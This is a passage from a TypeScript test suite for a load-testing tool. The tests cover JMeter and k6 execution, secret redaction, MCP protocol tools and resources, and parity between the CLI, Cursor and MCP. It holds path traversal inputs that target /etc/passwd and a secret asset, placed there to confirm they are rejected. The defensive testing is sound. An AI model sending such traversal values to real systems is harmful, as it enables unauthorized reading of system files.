        assetRegistry: registry,
      });

      const result = await executor.executeAsset({
        assetId: 'k6-catalog',
        engine: 'k6',
        profile: 'smoke',
        customProfile: { vus: 2, durationSeconds: 10 },
        customEngineRunner: async (params) => {
          observedEnv = params.envOverrides;
          return {
            engineVersion: 'k6 v0.54.0 (mock)',
            resultsContent: SYNTHETIC_K6_JSON_RESULT,
            engineLogContent: 'k6 run completed',
          };
        },
      });

      expect(result.run.status).toBe('completed');
      expect(result.run.engine).toBe('k6');
      expect(observedEnv['APE_VUS']).toBe('2');
      expect(observedEnv['APE_DURATION']).toBe('10s');
      expect(sha256(await readFile(scriptPath, 'utf8'))).toBe(beforeHash);

      // Live k6 execution with non-existent binary MUST fail closed with clear prerequisite error
      await expect(
        executor.executeAsset({
          assetId: 'k6-catalog',
          engine: 'k6',
          profile: 'smoke',
          k6Binary: 'nonexistent-k6-binary-ape-check',
        }),
      ).rejects.toThrow(ApeError);
    });

    it('passes JMeter ephemeral secrets via -q <temp.properties> (not -J args), deletes temp file, and leaks zero raw secrets', async () => {
      const syntheticSecret = 'ApeTestSecret_998877';
      const secretEnvName = 'APE_TEST_SECRET_WS8A_TOKEN';
      process.env[secretEnvName] = syntheticSecret;

      try {
        const policy = new PolicyEngine({
          ...DEFAULT_SECURITY_POLICY,
          allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
          readOnlyByDefault: false,
        });
        const registry = new PerformanceAssetRegistry(tmpDir);
        await registry.registerAsset({
          assetId: 'secret-hygiene-jmx',
          applicationId: 'shop-qa',
          name: 'Secret Hygiene JMX',
          version: '1.0.0',
          origin: 'ape-generated',
          source: 'compiled',
          description: 'P14 test performance asset',
          status: 'ACTIVE',
          defaultEnvironment: 'qa',
          environments: {
            qa: {
              baseUrl: 'http://127.0.0.1:8080',
              allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
              authVaultRef: 'ape_test_secret_ws8a_token',
            },
          },
          scripts: [{ engine: 'jmeter', content: VALID_JMX_SCRIPT }],
        });

        // Create a fake JMeter binary that captures argv, reads the -q properties file, and emits a valid JTL
        const capturedArgsPath = path.join(tmpDir, 'captured-jmeter-args.json');
        const capturedPropsPath = path.join(tmpDir, 'captured-q-props.txt');
        const fakeDriverJs = path.join(tmpDir, 'fake-jmeter-driver.mjs');
        await writeFile(
          fakeDriverJs,
          `import { readFileSync, writeFileSync } from 'node:fs';
const args = process.argv.slice(2);
if (args.includes('-v')) {
  console.log('Apache JMeter 5.6.3 (fake-hygiene-harness)');
  process.exit(0);
}
writeFileSync(${JSON.stringify(capturedArgsPath)}, JSON.stringify(args), 'utf8');
const qIdx = args.indexOf('-q');
if (qIdx >= 0 && args[qIdx + 1]) {
  writeFileSync(${JSON.stringify(capturedPropsPath)}, readFileSync(args[qIdx + 1], 'utf8'), 'utf8');
}
const lIdx = args.indexOf('-l');
if (lIdx >= 0 && args[lIdx + 1]) {
  writeFileSync(args[lIdx + 1], ${JSON.stringify(SYNTHETIC_JTL_RESULT)}, 'utf8');
}
const jIdx = args.indexOf('-j');
if (jIdx >= 0 && args[jIdx + 1]) {
  writeFileSync(args[jIdx + 1], 'INFO jmeter: simulated log with ' + ${JSON.stringify(syntheticSecret)} + '\\n', 'utf8');
}
process.exit(0);
`,
          'utf8',
        );

        const isWin = process.platform === 'win32';
        const fakeJmeterBin = path.join(tmpDir, isWin ? 'fake-jmeter.cmd' : 'fake-jmeter.sh');
        if (isWin) {
          await writeFile(
            fakeJmeterBin,
            `@echo off\r\n"${process.execPath}" "${fakeDriverJs}" %*\r\n`,
            'utf8',
          );
        } else {
          await writeFile(
            fakeJmeterBin,
            `#!/bin/sh\nexec "${process.execPath}" "${fakeDriverJs}" "$@"\n`,
            'utf8',
          );
          await chmod(fakeJmeterBin, 0o755);
        }

        const executor = new PerformanceAssetExecutor({
          workspaceRoot: tmpDir,
          policyEngine: policy,
          secretProvider: new LocalSecretProvider(tmpDir),
          assetRegistry: registry,
          jmeterBinary: fakeJmeterBin,
        });

        const execRes = await executor.executeAsset({
          assetId: 'secret-hygiene-jmx',
          engine: 'jmeter',
          profile: 'smoke',
        });
        expect(execRes.run.status).toBe('completed');

        // 1. Verify secret was passed via -q <temp.properties>, NEVER in -J CLI args
        const capturedArgs = JSON.parse(await readFile(capturedArgsPath, 'utf8')) as string[];
        expect(capturedArgs.join(' ')).not.toContain(syntheticSecret);
        expect(capturedArgs.some((a) => a.startsWith('-Jape.auth.token'))).toBe(false);
        const qIndex = capturedArgs.indexOf('-q');
        expect(qIndex).toBeGreaterThan(-1);
        const qFilePath = capturedArgs[qIndex + 1] ?? '';
        expect(qFilePath).toContain('.ephemeral-secrets-');
        expect(qFilePath.endsWith('.properties')).toBe(true);

        // Verify the secret actually reached JMeter via the -q file during execution
        const qPropsContent = await readFile(capturedPropsPath, 'utf8');
        expect(qPropsContent).toContain(`ape.auth.token=${syntheticSecret}`);

        // 2. Verify temp properties file was DELETED after execution
        await expect(stat(qFilePath)).rejects.toThrow();

        // 3. Verify zero raw occurrences in run artifacts
        const runDir = path.join(
          tmpDir,
          'artifacts',
          'runs',
          'secret-hygiene-jmx',
          execRes.run.runId,
        );
        for (const artifact of [
          'execution-config.json',
          'execution.json',
          'engine.log',
          'jmeter.log',
        ]) {
          const content = await readFile(path.join(runDir, artifact), 'utf8');
          expect(content, `Secret leaked in ${artifact}`).not.toContain(syntheticSecret);
        }

        // 4. Verify no stray jmeter.log in workspace root
        await expect(stat(path.join(tmpDir, 'jmeter.log'))).rejects.toThrow();
      } finally {
        delete process.env['APE_TEST_SECRET_WS8A_TOKEN'];
      }
    });
  });

  // ============================================================================
  // 4. Full MCP Protocol, Tools, Resources, Prompts, Streaming, Cancellation & Stdio
  // ============================================================================

  describe('4. Full MCP Protocol, Tools, Resources, Prompts, Streaming, Cancellation & Stdio', () => {
    it('supports initialize, tools/list (all 36 tools), resources, prompts, redaction, event streaming, and cancellation', async () => {
      const notifications: JsonRpcNotification[] = [];
      const mcp = new ApeMcpServer(tmpDir, {
        knownSecrets: ['McpTopSecretValue_778899'],
        onNotification: (n) => {
          notifications.push(n);
        },
      });

      try {
        // 1. initialize
        const initRes = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 1,
          method: 'initialize',
          params: {},
        });
        expect(initRes.error).toBeUndefined();
        const caps = (initRes.result as { capabilities: Record<string, unknown> }).capabilities;
        expect(caps['tools']).toBeDefined();
        expect(caps['resources']).toBeDefined();
        expect(caps['prompts']).toBeDefined();
        expect(caps['logging']).toBeDefined();

        // 2. tools/list exposes all 36 tools including every Section 9 tool name
        const toolsRes = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 2,
          method: 'tools/list',
        });
        const tools = (toolsRes.result as { tools: Array<{ name: string }> }).tools;
        expect(tools).toHaveLength(36);
        const toolNames = tools.map((t) => t.name);
        const requiredSection9Tools = [
          'ape_list_assets',
          'ape_get_asset',
          'ape_validate_asset',
          'ape_import_asset',
          'ape_list_asset_versions',
          'ape_get_asset_manifest',
          'ape_execute_asset',
          'ape_get_asset_run',
          'ape_list_asset_runs',
          'ape_cancel_asset_run',
          'ape_resume_asset_run',
          'ape_get_asset_report',
          'ape_start_recording',
          'ape_stop_recording',
          'ape_build_journey',
          'ape_validate_journey',
          'ape_analyze_correlations',
          'ape_compile_jmeter',
          'ape_compile_k6',
          'ape_replay_journey',
          'ape_execute_load_test',
        ];
        for (const reqTool of requiredSection9Tools) {
          expect(toolNames, `Missing MCP tool ${reqTool}`).toContain(reqTool);
        }

        // Seed an asset + completed run via registry/executor so resource reads return live data
        const registry = new PerformanceAssetRegistry(tmpDir);
        await registry.registerAsset({
          assetId: 'mcp-test-asset',
          applicationId: 'shop-qa',
          name: 'MCP Test Asset',
          version: '1.0.0',
          origin: 'ape-generated',
          source: 'compiled',
          description: 'P14 test performance asset',
          status: 'ACTIVE',
          defaultEnvironment: 'qa',
          replayReport: makePassingReplayReport('shop-qa'),
          environments: {
            qa: { baseUrl: 'http://127.0.0.1:8080', allowedDomains: ['127.0.0.1', 'localhost'] },
          },
          scripts: [{ engine: 'jmeter', content: VALID_JMX_SCRIPT }],
        });

        const executor = new PerformanceAssetExecutor({
          workspaceRoot: tmpDir,
          policyEngine: new PolicyEngine({
            ...DEFAULT_SECURITY_POLICY,
            allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
            readOnlyByDefault: false,
          }),
          secretProvider: new LocalSecretProvider(tmpDir),
          assetRegistry: registry,
          customEngineRunner: async () => ({
            engineVersion: 'Apache JMeter 5.6.3 (mock)',
            resultsContent: SYNTHETIC_JTL_RESULT,
            engineLogContent: 'ok',
          }),
        });
        const runResult = await executor.executeAsset({
          assetId: 'mcp-test-asset',
          engine: 'jmeter',
          profile: 'smoke',
        });

        // 3. resources/list & resources/templates/list & resources/read
        const resList = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 3,
          method: 'resources/list',
        });
        const resources = (resList.result as { resources: Array<{ uri: string }> }).resources;
        expect(resources.map((r) => r.uri)).toEqual(
          expect.arrayContaining(['ape://assets', 'ape://workspace/status']),
        );

        const tmplList = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 4,
          method: 'resources/templates/list',
        });
        const templates = (tmplList.result as { resourceTemplates: Array<{ uriTemplate: string }> })
          .resourceTemplates;
        expect(templates.map((t) => t.uriTemplate)).toEqual(
          expect.arrayContaining([
            'ape://assets/{assetId}/manifest',
            'ape://assets/{assetId}/versions',
            'ape://assets/{assetId}/runs',
            'ape://runs/{runId}/report',
          ]),
        );

        const resourceUris = [
          'ape://assets',
          'ape://workspace/status',
          'ape://assets/mcp-test-asset/manifest',
          'ape://assets/mcp-test-asset/versions',
          'ape://assets/mcp-test-asset/runs',
          `ape://runs/${runResult.run.runId}/report`,
        ];
        for (const uri of resourceUris) {
          const readRes = await mcp.handleJsonRpc({
            jsonrpc: '2.0',
            id: `read-${uri}`,
            method: 'resources/read',
            params: { uri },
          });
          expect(
            readRes.error,
            `Failed reading ${uri}: ${JSON.stringify(readRes.error)}`,
          ).toBeUndefined();
          const contents = (readRes.result as { contents: Array<{ text: string }> }).contents;
          expect(contents[0]?.text.length).toBeGreaterThan(2);
        }

        // Path traversal rejection in resource URI and tool arguments
        const traversalRes = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 10,
          method: 'resources/read',
          params: { uri: 'ape://assets/../../etc/passwd/manifest' },
        });
        expect(traversalRes.error).toBeDefined();

        const traversalTool = await mcp.callTool('ape_get_asset', {
          assetId: '../secret-asset',
        });
        expect(traversalTool.isError).toBe(true);

        // 4. prompts/list & prompts/get for all 4 prompts
        const promptsList = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 11,
          method: 'prompts/list',
        });
        const prompts = (promptsList.result as { prompts: Array<{ name: string }> }).prompts;
        expect(prompts).toHaveLength(4);
        const promptCalls: ReadonlyArray<{ name: string; args: Record<string, string> }> = [
          {
            name: 'ape_execute_asset_workflow',
            args: { assetId: 'mcp-test-asset', engine: 'jmeter', profile: 'smoke' },
          },
          {
            name: 'ape_import_script_review',
            args: { filePath: 'scripts/test.jmx', applicationId: 'shop-qa', engine: 'jmeter' },
          },
          {
            name: 'ape_record_to_reusable_asset',
            args: { applicationId: 'shop-qa', journeyName: 'Checkout' },
          },
          { name: 'ape_analyze_asset_run', args: { runId: runResult.run.runId } },
        ];
        for (const p of promptCalls) {
          const pRes = await mcp.handleJsonRpc({
            jsonrpc: '2.0',
            id: `prompt-${p.name}`,
            method: 'prompts/get',
            params: { name: p.name, arguments: p.args },
          });
          expect(pRes.error, `Prompt ${p.name} failed`).toBeUndefined();
          const msgs = (pRes.result as { messages: Array<{ content: { text: string } }> }).messages;
          expect(msgs.length).toBeGreaterThan(0);
        }

        // 5. Secret redaction in MCP error messages & responses
        const redactedErr = await mcp.callTool('ape_get_asset', {
          assetId: 'McpTopSecretValue_778899',
        });
        expect(redactedErr.isError).toBe(true);
        expect(redactedErr.content[0]?.text).not.toContain('McpTopSecretValue_778899');

        // 6. RuntimeEventStream -> MCP notifications/message forwarding via public MCP tool call
        await mcp.callTool('ape_execute_asset', {
          assetId: 'mcp-test-asset',
          engine: 'jmeter',
          profile: 'stress',
        });
        const logNotifs = notifications.filter((n) => n.method === 'notifications/message');
        expect(logNotifs.length).toBeGreaterThan(0);
        expect(JSON.stringify(logNotifs)).not.toContain('McpTopSecretValue_778899');

        // 7. notifications/cancelled handling
        const cancelRes = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 99,
          method: 'notifications/cancelled',
          params: { requestId: 12345, reason: 'Client requested abort' },
        });
        expect(cancelRes.error).toBeUndefined();
      } finally {
        await mcp.dispose();
      }
    });

    it('passes live stdio subprocess smoke test via node packages/mcp/dist/bin.js', async () => {
      const binPath = path.join(REPO_ROOT, 'packages', 'mcp', 'dist', 'bin.js');
      const requests = [
        JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: {} }),
        JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/list' }),
        JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'resources/list' }),
        JSON.stringify({ jsonrpc: '2.0', id: 4, method: 'prompts/list' }),
      ];

      const responses = await new Promise<Array<{ id: number; result?: Record<string, unknown> }>>(
        (resolvePromise, rejectPromise) => {
          const child = spawn(process.execPath, [binPath, '--workspace', tmpDir], {
            cwd: REPO_ROOT,
            stdio: ['pipe', 'pipe', 'pipe'],
          });

          let stdoutBuf = '';
          let stderrBuf = '';
          const parsed: Array<{ id: number; result?: Record<string, unknown> }> = [];
          const timer = setTimeout(() => {
            child.kill();
            rejectPromise(new Error(`MCP stdio smoke test timed out. stderr=${stderrBuf}`));
          }, 15_000);

          child.stdout.setEncoding('utf8');
          child.stdout.on('data', (chunk: string) => {
            stdoutBuf += chunk;
            const lines = stdoutBuf.split(/\r?\n/);
            stdoutBuf = lines.pop() ?? '';
            for (const line of lines) {
              const trimmed = line.trim();
              if (!trimmed) continue;
              const obj = JSON.parse(trimmed) as { id?: number; result?: Record<string, unknown> };
              if (typeof obj.id === 'number') {
                parsed.push({ id: obj.id, ...(obj.result ? { result: obj.result } : {}) });
              }
            }
            if (parsed.length >= 4) {
              clearTimeout(timer);
              child.stdin.end();
              child.kill();
              resolvePromise(parsed);
            }
          });

          child.stderr.setEncoding('utf8');
          child.stderr.on('data', (chunk: string) => {
            stderrBuf += chunk;
          });
          child.on('error', (err) => {
            clearTimeout(timer);
            rejectPromise(err);
          });

          child.stdin.write(`${requests.join('\n')}\n`);
        },
      );

      expect(responses).toHaveLength(4);
      const byId = new Map(responses.map((r) => [r.id, r.result]));
      expect(byId.get(1)?.['capabilities']).toBeDefined();
      expect((byId.get(2)?.['tools'] as unknown[])?.length).toBe(36);
      expect((byId.get(3)?.['resources'] as unknown[])?.length).toBe(2);
      expect((byId.get(4)?.['prompts'] as unknown[])?.length).toBe(4);
    }, 20_000);
  });

  // ============================================================================
  // 5. Cursor Integration & Runtime Parity Tests
  // ============================================================================

  describe('5. Cursor Integration & Runtime Parity', () => {
    it('verifies all 16 required Cursor commands, rules, agents, and valid .cursor/mcp.json', async () => {
      const requiredCommands = [
        '.cursor/commands/ape.md',
        '.cursor/commands/ape-record.md',
        '.cursor/commands/ape-journey.md',
        '.cursor/commands/ape-correlate.md',
        '.cursor/commands/ape-data.md',
        '.cursor/commands/ape-compile.md',
        '.cursor/commands/ape-replay.md',
        '.cursor/commands/ape-load.md',
        '.cursor/commands/ape-analyze.md',
        '.cursor/commands/ape-report.md',
        '.cursor/commands/ape-asset.md',
        '.cursor/commands/ape-asset-run.md',
        '.cursor/commands/ape-asset-import.md',
        '.cursor/commands/ape-asset-report.md',
        '.cursor/commands/ape-asset-list.md',
        '.cursor/commands/ape-github.md',
      ];
      for (const rel of requiredCommands) {
        const content = await readFile(path.join(REPO_ROOT, rel), 'utf8');
        expect(content.trim().length, `Empty command file ${rel}`).toBeGreaterThan(20);
      }

      const requiredFiles = [
        '.cursor/rules/ape-assets-mcp.mdc',
        '.cursor/agents/ape-asset-operator.md',
        '.cursor/agents/ape-performance-engineer.md',
      ];
      for (const rel of requiredFiles) {
        const content = await readFile(path.join(REPO_ROOT, rel), 'utf8');
        expect(content.trim().length, `Empty config file ${rel}`).toBeGreaterThan(20);
      }

      const mcpJsonRaw = await readFile(path.join(REPO_ROOT, '.cursor', 'mcp.json'), 'utf8');
      const mcpJson = JSON.parse(mcpJsonRaw) as { mcpServers?: Record<string, unknown> };
      expect(mcpJson.mcpServers).toBeDefined();
      expect(Object.keys(mcpJson.mcpServers ?? {}).length).toBeGreaterThan(0);
    });

    it('routes /ape-github through runtime.facade as strictly informational and read-only', async () => {
      const runtime = await createApeRuntime({ workspaceRoot: tmpDir, mode: 'non_interactive' });
      try {
        const res = await runtime.facade.executeInput('/ape-github status', { mode: 'cursor' });
        expect(res.status).toBe('completed');
        expect(res.command).toBe('/ape-github');
        expect(res.data?.['readOnly']).toBe(true);
        expect(res.summary.toLowerCase()).toContain('read-only');
      } finally {
        await runtime.dispose();
      }
    });

    it('parses NL prompt "Run customer-payment using JMeter with the smoke profile against QA" into /ape-asset-run', () => {
      const parser = new NaturalLanguageIntentParser();
      const parsed = parser.parse(
        'Run customer-payment using JMeter with the smoke profile against QA',
      );
      expect(parsed.resolvedCommand).toBe('/ape-asset-run');
      expect(parsed.args).toContain('customer-payment');
      expect(parsed.flags['engine']).toBe('jmeter');
      expect(parsed.flags['profile']).toBe('smoke');
      expect(String(parsed.flags['environment'] ?? '').toLowerCase()).toBe('qa');
    });

    it('proves CLI, Cursor/Runtime Facade, and MCP return equivalent asset list, manifest, validation, and run/report data', async () => {
      const registry = new PerformanceAssetRegistry(tmpDir);
      await registry.registerAsset({
        assetId: 'parity-asset',
        applicationId: 'shop-qa',
        name: 'Parity Asset',
        version: '1.0.0',
        origin: 'ape-generated',
        source: 'compiled',
        description: 'P14 test performance asset',
        status: 'ACTIVE',
        defaultEnvironment: 'qa',
        environments: {
          qa: { baseUrl: 'http://127.0.0.1:8080', allowedDomains: ['127.0.0.1', 'localhost'] },
        },
        scripts: [{ engine: 'jmeter', content: VALID_JMX_SCRIPT }],
      });

      const executor = new PerformanceAssetExecutor({
        workspaceRoot: tmpDir,
        policyEngine: new PolicyEngine({
          ...DEFAULT_SECURITY_POLICY,
          allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
          readOnlyByDefault: false,
        }),
        secretProvider: new LocalSecretProvider(tmpDir),
        assetRegistry: registry,
        customEngineRunner: async () => ({
          engineVersion: 'Apache JMeter 5.6.3 (mock)',
          resultsContent: SYNTHETIC_JTL_RESULT,
          engineLogContent: 'ok',
        }),
      });
      const seededRun = await executor.executeAsset({
        assetId: 'parity-asset',
        engine: 'jmeter',
        profile: 'smoke',
      });

      // 1. CLI surface
      const cliListCap = makeCliCapture(tmpDir);
      expect(await runCli(['asset', 'list', '--json'], cliListCap.io)).toBe(0);
      const cliList = JSON.parse(cliListCap.getStdout()) as { assets: Array<{ assetId: string }> };

      const cliShowCap = makeCliCapture(tmpDir);
      expect(await runCli(['asset', 'show', 'parity-asset', '--json'], cliShowCap.io)).toBe(0);
      const cliShow = JSON.parse(cliShowCap.getStdout()) as {
        manifest: { assetId: string; version: string; manifestChecksum: string };
      };

      const cliValCap = makeCliCapture(tmpDir);
      expect(await runCli(['asset', 'validate', 'parity-asset', '--json'], cliValCap.io)).toBe(0);
      const cliVal = JSON.parse(cliValCap.getStdout()) as { valid: boolean };

      const cliRepCap = makeCliCapture(tmpDir);
      expect(await runCli(['asset', 'report', seededRun.run.runId, '--json'], cliRepCap.io)).toBe(
        0,
      );
      const cliRep = JSON.parse(cliRepCap.getStdout()) as { run: AssetRunRecord };

      // 2. Cursor / Runtime Facade surface
      const runtime = await createApeRuntime({ workspaceRoot: tmpDir, mode: 'non_interactive' });
      let cursorListAssets: Array<{ assetId: string }> = [];
      let cursorManifest:
        { assetId: string; version: string; manifestChecksum: string } | undefined;
      let cursorValValid = false;
      let cursorReportRunId = '';
      try {
        const cList = await runtime.facade.executeInput('/ape-asset-list', { mode: 'cursor' });
        cursorListAssets = (cList.data?.['assets'] as Array<{ assetId: string }>) ?? [];

        const cShow = await runtime.facade.executeInput('/ape-asset-show parity-asset', {
          mode: 'cursor',
        });
        cursorManifest = cShow.data?.['manifest'] as
          { assetId: string; version: string; manifestChecksum: string } | undefined;

        const cVal = await runtime.facade.executeInput('/ape-asset-validate parity-asset', {
          mode: 'cursor',
        });
        cursorValValid = Boolean(cVal.data?.['valid']);

        const cRep = await runtime.facade.executeInput(`/ape-asset-report ${seededRun.run.runId}`, {
          mode: 'cursor',
        });
        cursorReportRunId = (cRep.data?.['run'] as AssetRunRecord | undefined)?.runId ?? '';
      } finally {
        await runtime.dispose();
      }

      // 3. MCP surface (via handleJsonRpc)
      const mcp = new ApeMcpServer(tmpDir);
      let mcpListAssets: Array<{ assetId: string }> = [];
      let mcpManifest: { assetId: string; version: string; manifestChecksum: string } | undefined;
      let mcpValValid = false;
      let mcpReportRunId = '';
      try {
        const mListRpc = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 1,
          method: 'tools/call',
          params: { name: 'ape_list_assets', arguments: {} },
        });
        const mListText =
          (mListRpc.result as { content: Array<{ text: string }> }).content[0]?.text ?? '{}';
        mcpListAssets = (JSON.parse(mListText) as { assets: Array<{ assetId: string }> }).assets;

        const mManRpc = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 2,
          method: 'tools/call',
          params: { name: 'ape_get_asset_manifest', arguments: { assetId: 'parity-asset' } },
        });
        const mManText =
          (mManRpc.result as { content: Array<{ text: string }> }).content[0]?.text ?? '{}';
        const mManParsed = JSON.parse(mManText) as {
          manifest?: { assetId: string; version: string; manifestChecksum: string };
          assetId?: string;
          version?: string;
          manifestChecksum?: string;
        };
        mcpManifest =
          mManParsed.manifest ??
          (mManParsed.assetId
            ? {
                assetId: mManParsed.assetId,
                version: mManParsed.version ?? '',
                manifestChecksum: mManParsed.manifestChecksum ?? '',
              }
            : undefined);

        const mValRpc = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 3,
          method: 'tools/call',
          params: { name: 'ape_validate_asset', arguments: { assetId: 'parity-asset' } },
        });
        const mValText =
          (mValRpc.result as { content: Array<{ text: string }> }).content[0]?.text ?? '{}';
        mcpValValid = Boolean((JSON.parse(mValText) as { valid: boolean }).valid);

        const mRepRpc = await mcp.handleJsonRpc({
          jsonrpc: '2.0',
          id: 4,
          method: 'tools/call',
          params: { name: 'ape_get_asset_report', arguments: { runId: seededRun.run.runId } },
        });
        const mRepText =
          (mRepRpc.result as { content: Array<{ text: string }> }).content[0]?.text ?? '{}';
        mcpReportRunId = (JSON.parse(mRepText) as { run: AssetRunRecord }).run.runId;
      } finally {
        await mcp.dispose();
      }

      // Assert strict 3-way parity across CLI, Cursor/Runtime, and MCP
      expect(cliList.assets.map((a) => a.assetId)).toEqual(['parity-asset']);
      expect(cursorListAssets.map((a) => a.assetId)).toEqual(['parity-asset']);
      expect(mcpListAssets.map((a) => a.assetId)).toEqual(['parity-asset']);

      expect(cliShow.manifest.manifestChecksum).toBe(cursorManifest?.manifestChecksum);
      expect(cliShow.manifest.manifestChecksum).toBe(mcpManifest?.manifestChecksum);
      expect(cliShow.manifest.version).toBe('1.0.0');
      expect(cursorManifest?.version).toBe('1.0.0');
      expect(mcpManifest?.version).toBe('1.0.0');

      expect(cliVal.valid).toBe(true);
      expect(cursorValValid).toBe(true);
      expect(mcpValValid).toBe(true);

      expect(cliRep.run.runId).toBe(seededRun.run.runId);
      expect(cursorReportRunId).toBe(seededRun.run.runId);
      expect(mcpReportRunId).toBe(seededRun.run.runId);

      // Ensure no stray files leaked into workspace root
      const rootEntries = await readdir(tmpDir);
      expect(rootEntries).not.toContain('jmeter.log');
    });
  });
});
